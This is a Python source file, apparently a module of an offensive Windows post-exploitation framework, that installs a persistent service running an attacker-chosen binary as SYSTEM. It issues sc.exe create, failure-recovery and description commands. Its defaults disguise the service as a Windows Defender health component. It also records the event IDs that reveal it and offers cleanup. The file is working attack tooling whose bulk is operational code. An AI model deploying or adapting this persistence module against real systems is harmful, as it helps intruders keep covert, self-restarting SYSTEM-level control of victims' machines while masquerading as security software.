"""
winxploit.modules.persistence.service_persist - Windows Service Persistence
============================================================================

Installs a persistent Windows service that auto-starts at boot and executes
the specified binary under ``NT AUTHORITY\\SYSTEM``.

**Mechanism**: Uses ``sc.exe`` to create a new Windows service with an
attacker-controlled ``binPath``.  The service start type is configurable
(auto / delayed_auto / demand).  Because services run independently of
user logon, this technique provides highly reliable persistence.

OPSEC considerations:
    - **HIGH**: Service creation is one of the noisiest persistence
      mechanisms.  It generates:
      * Security Event ID 4697 (A service was installed in the system)
      * System Event ID 7045 (A new service was installed)
      * Sysmon Event ID 1 (sc.exe process creation)
      * Sysmon Event ID 13 (registry modification under Services key)
      * Sysmon Event ID 7 (DLL/image load when service starts)
    - EDR products and Windows Defender actively monitor ``sc.exe`` usage.
    - The service is visible in ``services.msc`` and via ``sc query``.

Detection surface:
    - Security Event ID 4697 (service installation)
    - System Event ID 7045 (new service installed)
    - Sysmon Event ID 1 (sc.exe process creation)
    - Sysmon Event ID 7 (image loaded by service host)
    - Sysmon Event ID 13 (registry key modification)
    - Registry: ``HKLM\\SYSTEM\\CurrentControlSet\\Services\\<ServiceName>``

Prerequisites:
    - Local Administrator access is required.

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_START_TYPE_MAP = {
    "auto": "auto",
    "delayed_auto": "delayed-auto",
    "demand": "demand",
}

_SERVICE_REG_KEY = r"HKLM\SYSTEM\CurrentControlSet\Services"

# Failure action strings for sc.exe failure configuration
_FAILURE_ACTION_MAP = {
    "restart": "restart",
    "reboot": "reboot",
    "run_command": "run",
    "none": "",
}


class ServicePersistence(BaseModule):
    """Establish persistence by installing a Windows service.

    Creates a new Windows service with an attacker-controlled binary path
    and a configurable start type.  The service runs as SYSTEM and can be
    configured to auto-start at boot for reliable persistence.

    Features:
        - Configurable service recovery (failure) actions for resilience.
        - Input sanitization for service name and binary path.
        - Proper ``sc.exe`` syntax with ``binPath=``, ``start=``, etc.

    Workflow:
        1. Verify Administrator privileges.
        2. Check for existing services with the same name.
        3. Create the service with ``sc create``.
        4. Configure failure/recovery actions.
        5. Optionally set a description.
        6. Verify the service was created with ``sc query``.
        7. Record the artifact for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/service"
    description = (
        "Install a persistent Windows service that auto-starts at boot "
        "and executes a payload as NT AUTHORITY\\SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/sc-create",
        "https://docs.microsoft.com/en-us/windows/win32/services/services",
    ]
    mitre_attack = ["T1543.003"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Service creation (Security Event ID 4697)",
        "Service installed (System Event ID 7045)",
        "Registry modification under HKLM\\SYSTEM\\CurrentControlSet\\Services (Sysmon Event ID 13)",
        "sc.exe process creation (Sysmon Event ID 1)",
        "Service binary image load (Sysmon Event ID 7)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _service_created: bool
    _service_name: str

    def __init__(self) -> None:
        self._service_created = False
        self._service_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Internal service name (no spaces)",
            option_type=OptionType.STRING,
            required=True,
            default="WinDefHealthSvc",
        )
        self.register_option(
            name="DISPLAY_NAME",
            description="Human-readable display name for the service",
            option_type=OptionType.STRING,
            required=True,
            default="Windows Defender Health Service",
        )
        self.register_option(
            name="BINARY_PATH",
            description="Full path to the service binary on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="START_TYPE",
            description="Service start type",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=["auto", "delayed_auto", "demand"],
        )
        self.register_option(
            name="DESCRIPTION",
            description="Service description text",
            option_type=OptionType.STRING,
            required=False,
            default="Provides real-time protection and health monitoring.",
        )
        self.register_option(
            name="FAILURE_ACTION",
            description=(
                "Action on service failure (restart/reboot/run_command/none)"
            ),
            option_type=OptionType.ENUM,
            required=False,
            default="restart",
            choices=["restart", "reboot", "run_command", "none"],
        )
        self.register_option(
            name="FAILURE_RESET_SECONDS",
            description="Time in seconds after which to reset failure count",
            option_type=OptionType.INTEGER,
            required=False,
            default=86400,
        )
        self.register_option(
            name="FAILURE_DELAY_MS",
            description="Delay in milliseconds before failure action is taken",
            option_type=OptionType.INTEGER,
            required=False,
            default=5000,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for service persistence.

        Validates:
            1. Target is Windows.
            2. sc.exe is available.
            3. Administrator privileges are present.
            4. Service name is not already in use.
        """
        service_name = self.get_option("SERVICE_NAME")

        try:
            # OS check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # sc.exe
            stdout, _, rc = await self._exec(session, "where sc.exe")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="sc.exe not found on target"
                )

            # Admin check
            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Service creation requires Administrator privileges"
                )

            # Sanitize service name for query
            try:
                sanitized_name = sanitize_command_arg(service_name)
            except ValueError as exc:
                return CheckResult.not_vulnerable(
                    details=f"Invalid service name: {exc}"
                )

            # Service name collision
            stdout, _, rc = await self._exec(
                session,
                f'sc query "{sanitized_name}" 2>nul',
            )
            if rc == 0 and "service_name" in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        f"Service '{service_name}' already exists -- "
                        "the existing service must be removed first"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Service persistence available -- Administrator access "
                    f"confirmed, service name '{service_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Install the Windows service for persistence.

        Steps:
            1. Verify Administrator access.
            2. Sanitize inputs.
            3. Create the service with ``sc create``.
            4. Configure failure recovery actions.
            5. Set the service description.
            6. Verify the service with ``sc query``.
            7. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Windows Service")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        service_name = self.get_option("SERVICE_NAME")
        display_name = self.get_option("DISPLAY_NAME")
        binary_path = self.get_option("BINARY_PATH")
        start_type = str(self.get_option("START_TYPE")).lower()
        description = self.get_option("DESCRIPTION") or ""
        failure_action = str(self.get_option("FAILURE_ACTION") or "restart").lower()
        failure_reset = self.get_option("FAILURE_RESET_SECONDS") or 86400
        failure_delay = self.get_option("FAILURE_DELAY_MS") or 5000

        # Sanitize user-supplied inputs
        try:
            service_name = sanitize_command_arg(service_name)
            binary_path = sanitize_command_arg(binary_path)
            display_name = sanitize_command_arg(display_name)
            if description:
                description = sanitize_command_arg(description)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        self._service_name = service_name
        sc_start = _START_TYPE_MAP.get(start_type, "auto")

        output_lines.append(f"[*] Service name   : {service_name}")
        output_lines.append(f"[*] Display name   : {display_name}")
        output_lines.append(f"[*] Binary path    : {binary_path}")
        output_lines.append(f"[*] Start type     : {start_type} ({sc_start})")
        output_lines.append(f"[*] Description    : {description}")
        output_lines.append(f"[*] Failure action : {failure_action}")
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="Service creation requires Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            # Check existing service
            output_lines.append(
                f"[*] Checking for existing service '{service_name}' ..."
            )
            stdout, _, rc = await self._exec(
                session,
                f'sc query "{service_name}" 2>nul',
            )
            if rc == 0 and service_name.lower() in stdout.lower():
                output_lines.append(
                    f"[!] Service '{service_name}' already exists"
                )
                output_lines.append("[*] Attempting to stop and delete ...")
                await self._exec(session, f'sc stop "{service_name}" 2>nul')
                await self._exec(session, f'sc delete "{service_name}"')
                output_lines.append("[+] Existing service removed")
            else:
                output_lines.append(f"[+] Service name '{service_name}' is available")
            output_lines.append("")

            # Check binary exists
            output_lines.append("[*] Checking payload binary ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{binary_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                output_lines.append(
                    f"[!] Binary not found at {binary_path} -- "
                    "ensure it is deployed before next boot"
                )
            else:
                output_lines.append(f"[+] Binary confirmed: {binary_path}")
            output_lines.append("")

            # Create service
            # Note: sc.exe requires a space after each "keyword=" parameter
            output_lines.append("[*] Creating service ...")
            create_cmd = (
                f'sc create "{service_name}" '
                f'binPath= "{binary_path}" '
                f'start= {sc_start} '
                f'DisplayName= "{display_name}" '
                f'obj= LocalSystem'
            )
            stdout, stderr, rc = await self._exec(session, create_cmd)

            if rc != 0 and "SUCCESS" not in stdout.upper():
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Service creation failed: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._service_created = True
            output_lines.append(
                f"[+] Service '{service_name}' created successfully"
            )

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=service_name,
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'sc stop "{service_name}" & '
                        f'sc delete "{service_name}"'
                    ),
                    description=(
                        f"Windows service '{display_name}' ({service_name}) "
                        f"with binPath={binary_path}"
                    ),
                )
            )

            # Registry key artifact
            reg_path = f"{_SERVICE_REG_KEY}\\{service_name}"
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=reg_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'reg delete "{reg_path}" /f',
                    description=(
                        f"Service registry key for '{service_name}'"
                    ),
                )
            )
            output_lines.append("")

            # Configure failure/recovery actions
            if failure_action and failure_action != "none":
                output_lines.append("[*] Configuring service recovery actions ...")
                sc_action = _FAILURE_ACTION_MAP.get(failure_action, "restart")
                # sc failure: actions format is type/delay_ms/type/delay_ms/...
                # Configure 3 failure actions (1st, 2nd, subsequent)
                failure_cmd = (
                    f'sc failure "{service_name}" '
                    f'reset= {failure_reset} '
                    f'actions= {sc_action}/{failure_delay}'
                    f'/{sc_action}/{failure_delay}'
                    f'/{sc_action}/{failure_delay}'
                )
                stdout, _, rc = await self._exec(session, failure_cmd)
                if rc == 0 or "SUCCESS" in stdout.upper():
                    output_lines.append(
                        f"[+] Failure recovery configured: "
                        f"{sc_action} after {failure_delay}ms delay, "
                        f"reset after {failure_reset}s"
                    )
                else:
                    output_lines.append(
                        "[!] Failed to configure recovery actions (non-critical)"
                    )
                output_lines.append("")

            # Set description
            if description:
                output_lines.append("[*] Setting service description ...")
                desc_cmd = (
                    f'sc description "{service_name}" "{description}"'
                )
                stdout, _, rc = await self._exec(session, desc_cmd)
                if rc == 0:
                    output_lines.append("[+] Description set")
                else:
                    output_lines.append(
                        "[!] Failed to set description (non-critical)"
                    )
                output_lines.append("")

            # Verify
            output_lines.append("[*] Verifying service ...")
            stdout, _, rc = await self._exec(
                session,
                f'sc qc "{service_name}"',
            )
            if rc == 0 and stdout.strip():
                output_lines.append("[+] Service configuration:")
                for line in stdout.strip().splitlines()[:12]:
                    line = line.strip()
                    if line:
                        output_lines.append(f"    {line}")
            else:
                output_lines.append(
                    "[!] Could not query service (may still be created)"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Service     : {service_name}")
            output_lines.append(f"    Start type  : {start_type}")
            output_lines.append("    Context     : NT AUTHORITY\\SYSTEM")
            output_lines.append(f"    Binary      : {binary_path}")
            output_lines.append(f"    Recovery    : {failure_action}")
            output_lines.append(
                f"    Cleanup     : sc stop \"{service_name}\" && "
                f"sc delete \"{service_name}\""
            )
            output_lines.append("")
            output_lines.append("[*] Detection surface:")
            output_lines.append("    - Security Event ID 4697 (service installed)")
            output_lines.append("    - System Event ID 7045 (new service)")
            output_lines.append("    - Sysmon Event ID 1 (sc.exe process)")
            output_lines.append("    - Sysmon Event ID 7 (service binary loaded)")
            output_lines.append("    - Sysmon Event ID 13 (registry modification)")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Service persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "windows_service",
                "service_name": service_name,
                "display_name": display_name,
                "binary_path": binary_path,
                "start_type": start_type,
                "description": description,
                "run_as": "NT AUTHORITY\\SYSTEM",
                "failure_action": failure_action,
                "failure_reset_seconds": failure_reset,
                "failure_delay_ms": failure_delay,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1543.003"],
            next_recommended=[
                "persistence/scheduled_task",
                "persistence/wmi_event",
                "evasion/service_masquerade",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Stop and delete the service to undo persistence.

        Returns ``True`` if the service was successfully removed.
        """
        if not self._service_created or not self._service_name:
            return True

        try:
            # Stop the service first (ignore errors -- may not be running)
            await self._exec(
                session, f'sc stop "{self._service_name}" 2>nul'
            )

            # Delete the service
            stdout, stderr, rc = await self._exec(
                session, f'sc delete "{self._service_name}"'
            )

            if rc == 0 or "SUCCESS" in (stdout + stderr).upper():
                self._service_created = False
                return True

            # Verify deletion
            stdout, _, rc = await self._exec(
                session,
                f'sc query "{self._service_name}" 2>nul',
            )
            if rc != 0:
                self._service_created = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
